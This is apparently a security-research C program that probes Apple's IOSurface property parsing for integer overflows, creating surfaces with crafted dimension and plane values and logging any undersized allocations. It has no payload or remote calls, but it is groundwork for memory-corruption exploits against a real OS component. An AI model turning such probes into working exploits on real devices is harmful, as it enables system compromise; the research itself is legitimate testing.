/*
 * iosurface_overflow_probe.c — Targeted integer overflow probe for IOSurface::parse_properties
 *
 * Tests the three unprotected multiply patterns found via static RE:
 * 1. bytesPerElement * width * height with bit-35 check (passes if wraps < 2^35)
 * 2. 32-bit truncating mul: height * width * bytesPerPlane
 * 3. umaddl: field * (field >> shift) + offset
 *
 * Build (macOS arm64e):
 *   clang -O2 -framework IOSurface -framework CoreFoundation -o iosurface_overflow_probe iosurface_overflow_probe.c
 *
 * Build (iOS, Xcode):
 *   Add to AVEResearch project as a .c file, call probe_parse_properties_overflows() from bridge
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#include <mach/mach.h>

#ifdef __APPLE__
#include <os/log.h>
#endif

static FILE *g_log = NULL;

static void plog(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static IOSurfaceRef try_create(uint32_t width, uint32_t height,
                                uint32_t bpe, uint32_t bpr,
                                uint32_t pixel_format,
                                int num_planes,
                                uint32_t *plane_widths,
                                uint32_t *plane_heights,
                                uint32_t *plane_bpe,
                                uint32_t *plane_bpr,
                                const char *label) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);

    CFNumberRef w = CFNumberCreate(NULL, kCFNumberSInt32Type, &width);
    CFNumberRef h = CFNumberCreate(NULL, kCFNumberSInt32Type, &height);
    CFNumberRef b = CFNumberCreate(NULL, kCFNumberSInt32Type, &bpe);
    CFNumberRef r = CFNumberCreate(NULL, kCFNumberSInt32Type, &bpr);
    CFNumberRef pf = CFNumberCreate(NULL, kCFNumberSInt32Type, &pixel_format);

    CFDictionarySetValue(props, CFSTR("IOSurfaceWidth"), w);
    CFDictionarySetValue(props, CFSTR("IOSurfaceHeight"), h);
    CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerElement"), b);
    CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerRow"), r);
    CFDictionarySetValue(props, CFSTR("IOSurfacePixelFormat"), pf);

    if (num_planes > 0 && plane_widths) {
        CFMutableArrayRef planes = CFArrayCreateMutable(NULL, num_planes, &kCFTypeArrayCallBacks);
        for (int i = 0; i < num_planes; i++) {
            CFMutableDictionaryRef plane = CFDictionaryCreateMutable(
                NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
            CFNumberRef pw = CFNumberCreate(NULL, kCFNumberSInt32Type, &plane_widths[i]);
            CFNumberRef ph = CFNumberCreate(NULL, kCFNumberSInt32Type, &plane_heights[i]);
            CFNumberRef pb = CFNumberCreate(NULL, kCFNumberSInt32Type, &plane_bpe[i]);
            CFNumberRef pr = CFNumberCreate(NULL, kCFNumberSInt32Type, &plane_bpr[i]);
            CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneWidth"), pw);
            CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneHeight"), ph);
            CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneBytesPerElement"), pb);
            CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneBytesPerRow"), pr);
            CFArrayAppendValue(planes, plane);
            CFRelease(pw); CFRelease(ph); CFRelease(pb); CFRelease(pr);
            CFRelease(plane);
        }
        CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), planes);
        CFRelease(planes);
    }

    CFRelease(w); CFRelease(h); CFRelease(b); CFRelease(r); CFRelease(pf);

    plog("[%s] Creating: w=%u h=%u bpe=%u bpr=%u planes=%d\n",
         label, width, height, bpe, bpr, num_planes);
    if (num_planes > 0) {
        for (int i = 0; i < num_planes; i++) {
            plog("  plane[%d]: w=%u h=%u bpe=%u bpr=%u\n",
                 i, plane_widths[i], plane_heights[i], plane_bpe[i], plane_bpr[i]);
        }
    }

    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(props);

    if (surf) {
        size_t alloc = IOSurfaceGetAllocSize(surf);
        size_t actual_bpr = IOSurfaceGetBytesPerRow(surf);
        plog("  => CREATED! allocSize=%zu bytesPerRow=%zu\n", alloc, actual_bpr);

        if (num_planes > 0) {
            for (int i = 0; i < num_planes && i < (int)IOSurfaceGetPlaneCount(surf); i++) {
                size_t pbpr = IOSurfaceGetBytesPerRowOfPlane(surf, i);
                size_t pw = IOSurfaceGetWidthOfPlane(surf, i);
                size_t ph = IOSurfaceGetHeightOfPlane(surf, i);
                size_t pbe = IOSurfaceGetBytesPerElementOfPlane(surf, i);
                uint64_t expected = (uint64_t)pw * ph * pbe;
                plog("  plane[%d]: w=%zu h=%zu bpe=%zu bpr=%zu expected=%llu\n",
                     i, pw, ph, pbe, pbpr, expected);
                if (alloc < expected) {
                    plog("  !!! UNDERSIZED ALLOCATION: alloc=%zu < expected=%llu !!!\n",
                         alloc, expected);
                    plog("  !!! POTENTIAL INTEGER OVERFLOW VULNERABILITY !!!\n");
                }
            }
        }

        uint64_t expected_total = (uint64_t)width * height * bpe;
        if (alloc > 0 && alloc < expected_total && expected_total > (1ULL << 32)) {
            plog("  !!! GLOBAL UNDERSIZED: alloc=%zu < expected=%llu !!!\n",
                 alloc, expected_total);
        }
    } else {
        plog("  => REJECTED (NULL)\n");
    }
    return surf;
}

void probe_parse_properties_overflows(void) {
    /* Open log file for iOS */
    const char *docs = getenv("HOME");
    char logpath[512];
    if (docs) {
        snprintf(logpath, sizeof(logpath), "%s/Documents/overflow_probe.txt", docs);
    } else {
        snprintf(logpath, sizeof(logpath), "/tmp/overflow_probe.txt");
    }
    g_log = fopen(logpath, "w");
    plog("=== IOSurface parse_properties overflow probe ===\n\n");

    /* ---- Pattern 1: bit-35 check bypass ---- */
    /* The check is: (bpe * width * height + 7) >> 35 must be 0 */
    /* So product must be < 2^35 = 34359738368 */
    /* But if bpe * width overflows 64 bits... that's very hard. */
    /* More realistic: craft values where bpe*w*h is JUST under 2^35 */
    /* but the actual pixel data needs more than the allocated buffer */
    plog("--- Pattern 1: bit-35 overflow check bypass ---\n");
    {
        /* Large but under 2^35: 0xFFFF * 0x8001 * 0x8001 = ~2^47 (wraps in 64-bit) */
        /* Actually 0xFFFF * 0x8001 = 0x7FFF8001 (fits 32-bit) */
        /* 0x7FFF8001 * 0x8001 = 0x3FFFC0008001 (~44 bits) - too big for bit-35 */

        /* Try: bpe=4, width=65536, height=65536 → 4*65536*65536 = 2^34 = 16GB → rejected */
        /* Try: bpe=4, width=46341, height=46341 → ~8.58GB → rejected (bit 35 set) */
        /* Try: bpe=1, width=65535, height=65535 → ~4GB → bit 35 clear, passes! */
        /* Alloc would be (65535*65535+7)/8 = ~536MB */

        uint32_t pw[] = {65535};
        uint32_t ph[] = {65535};
        uint32_t pbpe[] = {1};
        uint32_t pbpr[] = {65535};  /* bpr = width * bpe */
        IOSurfaceRef s = try_create(65535, 65535, 1, 65535, 0x20202020,
                                     1, pw, ph, pbpe, pbpr, "P1a");
        if (s) CFRelease(s);

        /* Smaller test that won't OOM: bpe=1, w=4096, h=4096 */
        pw[0] = 4096; ph[0] = 4096; pbpe[0] = 1; pbpr[0] = 4096;
        s = try_create(4096, 4096, 1, 4096, 0x20202020,
                       1, pw, ph, pbpe, pbpr, "P1b-baseline");
        if (s) CFRelease(s);
    }

    /* ---- Pattern 2: 32-bit truncating multiply ---- */
    /* mul w9, w10, w9: height * width as 32-bit */
    /* If height=65536, width=65537: product = 65536*65537 = 4295032832 > 2^32 */
    /* Truncated to w32: 65536 (0x10000) */
    /* Then mul w9, w9, bytesPerPlane: 65536 * bpp */
    /* Compared against x8 (64-bit allocSize) */
    plog("\n--- Pattern 2: 32-bit truncating multiply ---\n");
    {
        /* Test: plane with w=65536, h=65537, bpe=1 */
        /* 32-bit product: (65536 * 65537) & 0xFFFFFFFF = 65536 */
        /* So validation thinks plane needs only 65536 bytes */
        /* But actual pixel count is 65536*65537 = ~4GB */
        uint32_t pw[] = {65536};
        uint32_t ph[] = {65537};
        uint32_t pbpe[] = {1};
        uint32_t pbpr[] = {65536};
        IOSurfaceRef s = try_create(65536, 65537, 1, 65536, 0x20202020,
                                     1, pw, ph, pbpe, pbpr, "P2a-trunc");
        if (s) {
            plog("  P2a: Surface CREATED with truncating dimensions!\n");
            size_t alloc = IOSurfaceGetAllocSize(s);
            uint64_t real = (uint64_t)65536 * 65537;
            if (alloc < real) {
                plog("  *** CONFIRMED UNDERSIZED: alloc=%zu real=%llu ***\n", alloc, real);
            }
            CFRelease(s);
        }

        /* Variant: w=0x10001, h=0x10001, bpe=1 */
        /* (0x10001 * 0x10001) & 0xFFFFFFFF = 0x20001 = 131073 */
        pw[0] = 0x10001; ph[0] = 0x10001; pbpe[0] = 1; pbpr[0] = 0x10001;
        s = try_create(0x10001, 0x10001, 1, 0x10001, 0x20202020,
                       1, pw, ph, pbpe, pbpr, "P2b-trunc");
        if (s) {
            size_t alloc = IOSurfaceGetAllocSize(s);
            uint64_t real = (uint64_t)0x10001 * 0x10001;
            plog("  P2b: alloc=%zu real=%llu ratio=%.2f\n",
                 alloc, real, (double)alloc / real);
            CFRelease(s);
        }

        /* Smaller variant that won't OOM: w=256, h=16777217 (0x1000001) */
        /* 256 * 16777217 = 4294967552 > 2^32 by 256 */
        /* Truncated: 256 */
        pw[0] = 256; ph[0] = 16777217; pbpe[0] = 1; pbpr[0] = 256;
        s = try_create(256, 16777217, 1, 256, 0x20202020,
                       1, pw, ph, pbpe, pbpr, "P2c-trunc-small");
        if (s) {
            size_t alloc = IOSurfaceGetAllocSize(s);
            uint64_t real = (uint64_t)256 * 16777217;
            plog("  P2c: alloc=%zu real=%llu\n", alloc, real);
            if (alloc < real) {
                plog("  *** CONFIRMED UNDERSIZED ***\n");
            }
            CFRelease(s);
        }
    }

    /* ---- Pattern 3: umaddl overflow ---- */
    /* umaddl x10, w28, w25, x9 where w28=field[0x1C], w25=field[0x18]>>shift, x9=offset */
    /* This is a tile/compression calculation */
    plog("\n--- Pattern 3: umaddl tile calculation ---\n");
    {
        /* These fields map to IOSurfacePlaneBase/IOSurfacePlaneOffset etc. */
        /* Test with large plane offset + dimensions */
        uint32_t pw[] = {4096, 4096};
        uint32_t ph[] = {4096, 4096};
        uint32_t pbpe[] = {4, 4};
        uint32_t pbpr[] = {16384, 16384};
        IOSurfaceRef s = try_create(4096, 4096, 4, 16384, 0x20202020,
                                     2, pw, ph, pbpe, pbpr, "P3a-multiplane");
        if (s) {
            plog("  P3a: planeCount=%zu\n", IOSurfaceGetPlaneCount(s));
            CFRelease(s);
        }
    }

    /* ---- Pattern 2 variants: bytesPerPlane as multiplier ---- */
    plog("\n--- Pattern 2 variants: bytesPerPlane amplification ---\n");
    {
        /* w=65536, h=65537, bytesPerPlane=4 */
        /* 32-bit: (65536*65537) & 0xFFFFFFFF = 65536 */
        /* Then 65536 * 4 = 262144 — validation thinks plane needs 256KB */
        /* Actual: 65536*65537*4 = ~16GB */
        uint32_t pw[] = {65536};
        uint32_t ph[] = {65537};
        uint32_t pbpe[] = {4};
        uint32_t pbpr[] = {262144};  /* 65536 * 4 */
        IOSurfaceRef s = try_create(65536, 65537, 4, 262144, 0x42475241,
                                     1, pw, ph, pbpe, pbpr, "P2d-bpp4");
        if (s) {
            size_t alloc = IOSurfaceGetAllocSize(s);
            plog("  P2d: alloc=%zu\n", alloc);
            CFRelease(s);
        }
    }

    /* ---- Mixed width/height that wraps at 32-bit boundary ---- */
    plog("\n--- 32-bit wrap edge cases ---\n");
    {
        /* w * h = exactly 2^32: w=65536, h=65536 */
        uint32_t pw[] = {65536};
        uint32_t ph[] = {65536};
        uint32_t pbpe[] = {1};
        uint32_t pbpr[] = {65536};
        IOSurfaceRef s = try_create(65536, 65536, 1, 65536, 0x20202020,
                                     1, pw, ph, pbpe, pbpr, "WRAP-exact32");
        if (s) {
            plog("  alloc=%zu\n", IOSurfaceGetAllocSize(s));
            CFRelease(s);
        }

        /* w * h = 2^32 + 1 */
        ph[0] = 65537;
        s = try_create(65536, 65537, 1, 65536, 0x20202020,
                       1, pw, ph, pbpe, pbpr, "WRAP-32plus1");
        if (s) {
            plog("  alloc=%zu\n", IOSurfaceGetAllocSize(s));
            CFRelease(s);
        }

        /* Small w, huge h to wrap: w=2, h=0x80000001 */
        pw[0] = 2; ph[0] = 0x80000001; pbpe[0] = 1; pbpr[0] = 2;
        s = try_create(2, 0x80000001, 1, 2, 0x20202020,
                       1, pw, ph, pbpe, pbpr, "WRAP-2xhuge");
        if (s) {
            size_t alloc = IOSurfaceGetAllocSize(s);
            uint64_t real = (uint64_t)2 * 0x80000001;
            plog("  alloc=%zu real=%llu\n", alloc, real);
            if (alloc < real) plog("  *** UNDERSIZED ***\n");
            CFRelease(s);
        }
    }

    plog("\n=== Probe complete ===\n");
    if (g_log) fclose(g_log);
}

#ifndef IOS_APP_BUILD
int main(void) {
    probe_parse_properties_overflows();
    return 0;
}
#endif
